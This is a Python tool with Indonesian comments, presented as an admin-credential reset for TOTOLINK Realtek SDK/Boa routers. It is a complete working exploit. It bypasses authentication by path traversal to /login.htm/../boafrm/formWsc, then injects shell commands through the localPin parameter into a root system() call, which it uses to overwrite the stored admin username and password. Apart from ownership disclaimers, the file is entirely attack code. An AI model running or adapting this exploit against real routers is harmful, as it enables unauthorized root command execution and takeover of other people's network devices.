#!/usr/bin/env python3
"""TOTOLINK Realtek SDK/Boa admin credential reset tool.

Gunakan HANYA pada router yang Anda miliki atau berwenang untuk dikelola.
Diuji pada TOTOLINK N355RT-Ad V1.0.0-B20230804.1835 (Boa/0.94.14rc21).

Ringkasan cara kerja:
  1. Auth bypass: kirim POST mentah ke /login.htm/../boafrm/<handler>
     (dispatcher Boa mencari substring /boafrm/ di path, sedangkan cek
     login melihat prefix /login.htm yang di-allowlist).
  2. Command injection: handler formWsc menjalankan
     `flash set HW_WLAN0_WSC_PIN <localPin>` lewat system(); kita isi
     localPin dengan `1;<perintah>;#` sehingga perintah kita ikut jalan
     sebagai root.
  3. Set kredensial baru lewat `flash set USER_NAME/USER_PASSWORD` (dan
     varian DEF_*), lalu verifikasi lewat API login.
"""

from __future__ import annotations

import argparse
import http.client
import json
import re
import secrets
import string
import sys
import time
from dataclasses import dataclass, field
from typing import Dict, Optional, Tuple
from urllib.parse import urlencode

VERSION = "1.0.0"

DEFAULT_PORT = 80
REQUEST_TIMEOUT = 10.0
INJECT_TIMEOUT = 45.0
WAIT_READY_TIMEOUT = 180.0
WAIT_READY_INTERVAL = 2.0

BYPASS_WSC_PATH = "/login.htm/../boafrm/formWsc"
LOGIN_API_PATH = "/boafrm/formLogin"
LOGIN_PAGE_PATH = "/login.htm"
LOGOUT_PAGE_PATH = "/logout.htm"
PASSWORD_PAGE_PATH = "/password.htm"

# Handler formWsc membentuk perintah:
#   flash set HW_WLAN0_WSC_PIN <localPin>
# lalu memanggil system(). Buffer perintah di firmware yang diuji berukuran
# 100 byte, jadi payload localPin harus lebih pendek dari sisa buffer.
LOCALPIN_PREFIX = "flash set HW_WLAN0_WSC_PIN "
LOCALPIN_BUFFER = 100

USERNAME_RE = re.compile(r"^[A-Za-z0-9]{1,15}$")
PASSWORD_RE = re.compile(r"^[A-Za-z0-9]{6,15}$")
WPS_PIN_RE = re.compile(r"^[0-9]{8}$")
LEAD_TOKEN_RE = re.compile(r"^[0-9]{1,8}$")
FLASH_NAME_RE = re.compile(r"^[A-Z0-9_]+$")
UNSAFE_VALUE_CHARS = set(";#'\"`\\$&|<>() \t\r\n")

FLASH_CREDENTIAL_VARS = (
    "USER_NAME",
    "USER_PASSWORD",
    "DEF_USER_NAME",
    "DEF_USER_PASSWORD",
)


class ResetError(RuntimeError):
    """Kegagalan umum selama proses reset."""


class PermissionDenied(ResetError):
    """Router menolak request karena sesi/sessionCheck (HTTP 403)."""


@dataclass
class Response:
    status: int
    headers: Dict[str, str] = field(default_factory=dict)
    body: bytes = b""

    @property
    def text(self) -> str:
        return self.body.decode("utf-8", "replace")

    @property
    def location(self) -> str:
        return self.headers.get("location", "")


def generate_credentials() -> Tuple[str, str]:
    """Buat username dan password acak yang lolos aturan form login TOTOLINK."""
    username = "admin" + "".join(secrets.choice(string.digits) for _ in range(4))
    alphabet = string.ascii_letters + string.digits
    while True:
        password = "".join(secrets.choice(alphabet) for _ in range(14))
        if any(c.isalpha() for c in password) and any(c.isdigit() for c in password):
            return username, password


def validate_username(username: str) -> None:
    if not isinstance(username, str) or not USERNAME_RE.fullmatch(username):
        raise ResetError("Username harus 1-15 karakter, hanya huruf dan angka.")


def validate_password(password: str) -> None:
    if not isinstance(password, str) or not PASSWORD_RE.fullmatch(password):
        raise ResetError("Password harus 6-15 karakter, hanya huruf dan angka.")


def validate_wps_pin(pin: str) -> None:
    if not isinstance(pin, str) or not WPS_PIN_RE.fullmatch(pin):
        raise ResetError("PIN WPS harus 8 digit angka.")


def normalize_host(value: str) -> str:
    host = (value or "").strip()
    if not host:
        raise ResetError("IP tujuan tidak boleh kosong.")
    if "://" in host:
        host = host.split("://", 1)[1]
    host = host.split("/", 1)[0]
    if not host or any(ch.isspace() for ch in host):
        raise ResetError("IP/host tujuan tidak valid.")
    return host


def build_localpin_payload(lead_token: str, command: str) -> Tuple[str, int]:
    """Susun nilai parameter localPin dan kembalikan (payload, total_panjang_perintah)."""
    if not isinstance(lead_token, str) or not LEAD_TOKEN_RE.fullmatch(lead_token):
        raise ResetError("lead_token harus berupa angka 1-8 digit.")
    if not isinstance(command, str) or not command:
        raise ResetError("Perintah injeksi tidak boleh kosong.")
    if any(c in command for c in "\r\n\x00"):
        raise ResetError("Perintah injeksi mengandung karakter kontrol.")
    payload = f"{lead_token};{command};#"
    total = len(LOCALPIN_PREFIX) + len(payload)
    if total >= LOCALPIN_BUFFER:
        raise ResetError(
            f"Perintah injeksi terlalu panjang ({total} byte; batas < {LOCALPIN_BUFFER})."
        )
    return payload, total


def extract_session_token(html: str) -> Optional[str]:
    """Ambil nilai input hidden name=sessionCheck dari halaman HTML terautentikasi."""
    for tag in re.findall(r"<input\b[^>]*>", html, re.IGNORECASE):
        if re.search(r"""name\s*=\s*["']?sessionCheck\b""", tag, re.IGNORECASE):
            match = re.search(r"""value\s*=\s*["']([0-9a-fA-F]{8,64})["']""", tag, re.IGNORECASE)
            if match:
                return match.group(1)
    return None


def build_login_body(username: str, password: str) -> bytes:
    payload = {
        "topicurl": "setting/setUserLogin",
        "username": username,
        "userpass": password,
        "checkcode": "",
        "userAgent": "Mozilla/5.0",
        "submit-url": "/login.htm",
    }
    return json.dumps(payload, separators=(",", ":")).encode("utf-8")


class TotolinkClient:
    """Klien HTTP minimal untuk eksploitasi TOTOLINK Boa (tanpa dependensi eksternal)."""

    def __init__(
        self,
        host: str,
        port: int = DEFAULT_PORT,
        verbose: bool = True,
        wait_timeout: float = WAIT_READY_TIMEOUT,
        request_timeout: float = REQUEST_TIMEOUT,
        lead_token: str = "1",
    ) -> None:
        if not LEAD_TOKEN_RE.fullmatch(lead_token or ""):
            raise ResetError("lead_token harus berupa angka 1-8 digit.")
        self.host = host
        self.port = int(port)
        self.verbose = verbose
        self.wait_timeout = float(wait_timeout)
        self.request_timeout = float(request_timeout)
        self.lead_token = lead_token
        self.session_token: Optional[str] = None

    # ------------------------------------------------------------------ HTTP
    def log(self, message: str) -> None:
        if self.verbose:
            print(message, flush=True)

    def _request(
        self,
        method: str,
        path: str,
        body: Optional[bytes] = None,
        headers: Optional[Dict[str, str]] = None,
        timeout: Optional[float] = None,
    ) -> Response:
        if isinstance(body, str):
            body = body.encode("utf-8")
        request_headers = {
            "Connection": "close",
            "User-Agent": "totolink-reset/%s" % VERSION,
        }
        if headers:
            request_headers.update(headers)
        conn = http.client.HTTPConnection(
            self.host, self.port, timeout=timeout if timeout is not None else self.request_timeout
        )
        try:
            conn.request(method, path, body=body, headers=request_headers)
            raw = conn.getresponse()
            data = raw.read()
            header_map = {key.lower(): value for key, value in raw.getheaders()}
            return Response(raw.status, header_map, data)
        finally:
            try:
                conn.close()
            except OSError:
                pass

    def check_ready(self, timeout: float = 3.0) -> bool:
        try:
            response = self._request("GET", LOGIN_PAGE_PATH, timeout=timeout)
        except (OSError, http.client.HTTPException):
            return False
        return response.status == 200 and b"TOTOLINK" in response.body

    def wait_ready(self) -> bool:
        deadline = time.monotonic() + self.wait_timeout
        while time.monotonic() < deadline:
            if self.check_ready():
                return True
            time.sleep(WAIT_READY_INTERVAL)
        return False

    def check_target(self) -> str:
        try:
            response = self._request(
                "GET", LOGIN_PAGE_PATH, timeout=max(self.request_timeout, 5.0)
            )
        except (OSError, http.client.HTTPException) as exc:
            raise ResetError(
                "Tidak dapat terhubung ke http://%s:%d (%s)." % (self.host, self.port, exc)
            ) from exc
        if response.status != 200 or b"TOTOLINK" not in response.body:
            raise ResetError("Target bukan halaman login TOTOLINK yang dikenal.")
        return response.headers.get("server", "")

    def fetch_session_token(self) -> Optional[str]:
        for path in (LOGOUT_PAGE_PATH, PASSWORD_PAGE_PATH):
            try:
                response = self._request("GET", path, timeout=5.0)
            except (OSError, http.client.HTTPException):
                continue
            if response.status != 200:
                continue
            token = extract_session_token(response.text)
            if token:
                self.session_token = token
                return token
        return None

    def _login_once(self, username: str, password: str) -> Tuple[str, Response]:
        response = self._request(
            "POST",
            LOGIN_API_PATH,
            body=build_login_body(username, password),
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            timeout=self.request_timeout,
        )
        text = response.text
        if response.status == 200 and text.strip() == "":
            return "ok", response
        if "lgerr6" in text:
            return "bad_username", response
        if "lgerr8" in text or "lgerr7" in text:
            return "bad_password", response
        return "unknown", response

    def login(self, username: str, password: str) -> Tuple[str, Response]:
        """Login lewat API JSON TOTOLINK. 'ok' = respons kosong HTTP 200."""
        return self._login_once(username, password)

    # ------------------------------------------------------------- injection
    def _post_wsc_form(self, fields: Dict[str, str]) -> Response:
        body = urlencode(fields).encode("utf-8")
        return self._request(
            "POST",
            BYPASS_WSC_PATH,
            body=body,
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            timeout=INJECT_TIMEOUT,
        )

    def _send_wsc_with_retry(self, fields: Dict[str, str], token: Optional[str]) -> Response:
        request_fields = dict(fields)
        if token:
            request_fields["sessionCheck"] = token
        try:
            return self._post_wsc_form(request_fields)
        except (OSError, http.client.HTTPException) as exc:
            self.log("  ! Koneksi terputus saat injeksi; menunggu router siap lalu mengulang...")
            if not self.wait_ready():
                raise ResetError("Router tidak kembali siap setelah injeksi.") from exc
            return self._post_wsc_form(request_fields)

    @staticmethod
    def _needs_session(response: Response) -> bool:
        if response.status == 403:
            return True
        return response.status == 302 and "login" in response.location.lower()

    def _post_wsc_authorized(self, fields: Dict[str, str]) -> Response:
        response = self._send_wsc_with_retry(fields, self.session_token)
        if not self._needs_session(response):
            return response

        # Jika token cached tidak berlaku, coba tanpa token (mungkin router reboot).
        if self.session_token:
            self.session_token = None
            response = self._send_wsc_with_retry(fields, None)
            if not self._needs_session(response):
                return response

        # IP ini mungkin sedang terautentikasi: ambil sessionCheck dari halaman logout.
        fresh = self.fetch_session_token()
        if fresh:
            response = self._send_wsc_with_retry(fields, fresh)
        return response

    def inject_command(self, command: str) -> Response:
        payload, _ = build_localpin_payload(self.lead_token, command)
        fields = {"localPin": payload, "submit-url": "/login.htm"}
        response = self._post_wsc_authorized(fields)

        if response.status == 200:
            return response
        if response.status == 302:
            location = response.location.lower()
            if "login" in location and "countdown" not in location:
                raise PermissionDenied(
                    "Auth bypass ditolak: router mengalihkan request ke halaman login."
                )
            return response
        if response.status == 403:
            raise PermissionDenied(
                "Router menolak request (HTTP 403): IP Anda kemungkinan masih terdaftar "
                "sebagai sesi login tetapi token sessionCheck tidak tersedia. "
                "Tunggu sesi kedaluwarsa (~10 menit) atau reboot router, lalu jalankan ulang tool."
            )
        if response.status == 404:
            raise ResetError(
                "Handler /boafrm/formWsc tidak ditemukan (HTTP 404). "
                "Firmware target mungkin bukan varian Realtek SDK/Boa yang didukung."
            )
        if response.status == 400:
            raise ResetError("Router menolak format request (HTTP 400).")
        raise ResetError("Respons tidak terduga dari formWsc: HTTP %d." % response.status)

    def set_flash(self, name: str, value: str) -> None:
        if not FLASH_NAME_RE.fullmatch(name):
            raise ResetError("Nama variabel flash tidak valid: %r" % (name,))
        if not value or any(ch in UNSAFE_VALUE_CHARS for ch in value):
            raise ResetError("Nilai untuk %s mengandung karakter yang tidak diizinkan." % name)
        self.inject_command("flash set %s %s" % (name, value))
        if not self.wait_ready():
            raise ResetError("Router tidak kembali siap setelah mengubah %s." % name)

    def reset_credentials(
        self,
        username: str,
        password: str,
        verify_attempts: int = 20,
        verify_interval: float = 2.0,
    ) -> None:
        validate_username(username)
        validate_password(password)

        steps = [
            ("USER_NAME", username),
            ("USER_PASSWORD", password),
            ("DEF_USER_NAME", username),
            ("DEF_USER_PASSWORD", password),
        ]
        total = len(steps)
        for index, (name, value) in enumerate(steps, start=1):
            self.log("[%d/%d] flash set %s ..." % (index, total, name))
            self.set_flash(name, value)
            self.log("        OK")

        self.log("[verifikasi] Login dengan kredensial baru ...")
        last_status = "belum dicoba"
        for attempt in range(1, max(1, verify_attempts) + 1):
            try:
                status, _ = self.login(username, password)
            except (OSError, http.client.HTTPException) as exc:
                status = "network_error: %s" % exc
            if status == "ok":
                self.log("[verifikasi] Login berhasil (percobaan ke-%d)." % attempt)
                return
            last_status = status
            if status == "bad_username":
                self.log("  username belum cocok; menunggu konfigurasi aktif (percobaan %d)..." % attempt)
            elif status == "bad_password":
                self.log("  password belum cocok; menunggu konfigurasi aktif (percobaan %d)..." % attempt)
            else:
                self.log("  respons login belum sukses (%s); menunggu..." % status)
            time.sleep(verify_interval)

        raise ResetError(
            "Verifikasi login gagal setelah %d percobaan (status terakhir: %s). "
            "Anda dapat menjalankan ulang tool." % (verify_attempts, last_status)
        )


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="totolink-reset",
        description=(
            "Reset username & password admin router TOTOLINK berbasis Realtek SDK/Boa "
            "tanpa reset fisik (auth bypass + command injection formWsc)."
        ),
        epilog=(
            "Contoh: ./totolink-reset  (lalu masukkan IP router saat diminta). "
            "Gunakan hanya pada perangkat yang Anda miliki/berwenang."
        ),
    )
    parser.add_argument("--ip", help="IP/host router tujuan; jika tidak diisi, tool akan menanyakannya.")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help="Port HTTP router (default: 80).")
    parser.add_argument("--username", help="Username admin baru (1-15 huruf/angka). Default: dibuat otomatis.")
    parser.add_argument("--password", help="Password admin baru (6-15 huruf/angka). Default: dibuat otomatis.")
    parser.add_argument("--wps-pin", dest="wps_pin", help="PIN WPS 8 digit yang dipulihkan (opsional).")
    parser.add_argument("--timeout", type=float, default=REQUEST_TIMEOUT, help="Timeout request dasar dalam detik (default: 10).")
    parser.add_argument("--wait", type=float, default=WAIT_READY_TIMEOUT, help="Batas waktu menunggu router siap dalam detik (default: 180).")
    parser.add_argument("--dry-run", action="store_true", help="Tampilkan rencana tanpa menghubungi router.")
    parser.add_argument("--quiet", action="store_true", help="Kurangi output progres.")
    parser.add_argument("--version", action="version", version="totolink-reset %s" % VERSION)
    return parser


def main(argv: Optional[list] = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)

    print("TOTOLINK Realtek SDK/Boa - Admin Credential Reset v%s" % VERSION)
    print("Gunakan hanya pada perangkat yang Anda miliki atau berwenang untuk dikelola.\n")

    host_value = args.ip
    if not host_value:
        try:
            host_value = input("IP tujuan router: ")
        except EOFError:
            host_value = ""

    try:
        host = normalize_host(host_value)
        if args.username is not None:
            validate_username(args.username)
            username = args.username
        else:
            username = None
        if args.password is not None:
            validate_password(args.password)
            password = args.password
        else:
            password = None
        if username is None or password is None:
            generated_username, generated_password = generate_credentials()
            username = username or generated_username
            password = password or generated_password
        wps_pin = None
        if args.wps_pin is not None:
            validate_wps_pin(args.wps_pin)
            wps_pin = args.wps_pin
    except ResetError as exc:
        print("GAGAL: %s" % exc, file=sys.stderr)
        return 2

    print("Target        : http://%s:%d/" % (host, args.port))
    print("Username baru : %s" % username)
    print("Password baru : %s" % password)
    if wps_pin:
        print("PIN WPS       : %s" % wps_pin)
    print()

    if args.dry_run:
        print("[DRY RUN] Tidak ada request yang dikirim ke router.")
        print("[DRY RUN] Rencana: bypass auth -> flash set USER_NAME, USER_PASSWORD, "
              "DEF_USER_NAME, DEF_USER_PASSWORD -> verifikasi login.")
        return 0

    client = TotolinkClient(
        host=host,
        port=args.port,
        verbose=not args.quiet,
        wait_timeout=args.wait,
        request_timeout=args.timeout,
        lead_token=wps_pin or "1",
    )
    try:
        server = client.check_target()
        print("Target terdeteksi: TOTOLINK (server: %s)\n" % (server or "tidak diketahui"), flush=True)
        client.reset_credentials(username, password)
    except ResetError as exc:
        print("\nGAGAL: %s" % exc, file=sys.stderr)
        print("Petunjuk: lihat docs/AI-GUIDE.md; router umumnya tetap bisa diakses dan tool dapat dijalankan ulang.", file=sys.stderr)
        return 1
    except KeyboardInterrupt:
        print("\nDibatalkan oleh pengguna.", file=sys.stderr)
        return 130

    print("\n=== BERHASIL ===")
    print("URL      : http://%s:%d/" % (host, args.port))
    print("Username : %s" % username)
    print("Password : %s" % password)
    if wps_pin:
        print("WPS PIN  : %s" % wps_pin)
    print("Simpan kredensial ini dengan aman; jangan disimpan di repo.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
